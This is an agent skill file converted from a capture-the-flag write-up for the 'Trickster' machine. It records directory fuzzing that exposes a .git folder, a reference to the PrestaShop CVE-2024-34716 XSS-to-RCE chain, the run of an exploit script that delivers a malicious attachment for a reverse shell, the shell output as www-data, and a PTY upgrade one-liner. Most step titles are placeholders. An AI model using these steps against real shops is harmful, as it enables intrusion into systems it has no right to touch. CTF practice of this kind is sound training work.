---
id: challenge-redirecting-8aaebe
name: Redirecting... (6cf328)
description: Public ctf 11 write-up for Redirecting....
category: misc
triggers: [redirecting..., general, ctf 11]
tools: [nmap, ffuf, dirb, curl, netcat, python, file, git, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-81d0eab5d63a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Redirecting...

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-81d0eab5d63a.json` (`TECH-29B64556727E3954`)
**Source validation:** `imported`

## When to use

- Redirecting...
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: Store information Trickster Store United States Email us: [admin@trickster.htb](mailto:admin@trickster.htb)

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
ffuf -u http://shop.trickster.htb/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 403

.git/HEAD [Status: 200, Size: 28, Words: 2, Lines: 2, Duration: 32ms]
```

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: CVE-2024-34716 – The Deceptive PNG Trap: Breaking Down the PNG-Driven Chain from XSS to Remote Code Execution on PrestaShop (<=8.1.5) https://ayoubmokhtar.com/post/png_driven_chain_xss_to_remote_code_execution_prestashop_8.1.5_cve-2024-34716/

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
python3 -m http.server 80

python3 exploit.py
[?] Please enter the URL (e.g., http://prestashop:8000): http://shop.trickster.htb
[?] Please enter your email: wither@trickster.htb
[?] Please enter your message: hello
[?] Please provide the path to your HTML file: ./exploit.html
[X] Yay! Your exploit was sent successfully!
[X] Once a CS agent clicks on attachement, you'll get a SHELL
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 52956 Linux trickster 5.15.0-121-generic #131-Ubuntu SMP Fri Aug 9 08:29:53 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux 08:18:29 up 2:46, 1 user, load average: 0.10, 0.11, 0.18 USER TTY FROM LOGIN@ IDLE JCPU PCPU WHAT james pts/0 {target_ip} 07:41 3:41 0.07s 0.07s -bash uid=33(www-data) gid=33(www-data) groups=33(www-data) /bin/sh: 0: can't access tty; job control turned off $

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: upgrade to PTY python3 -c 'import pty;pty.spawn("bash")' ^Z stty raw -echo; fg

## Placeholders to review

`FUZZ`, `HEAD`, `SHELL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
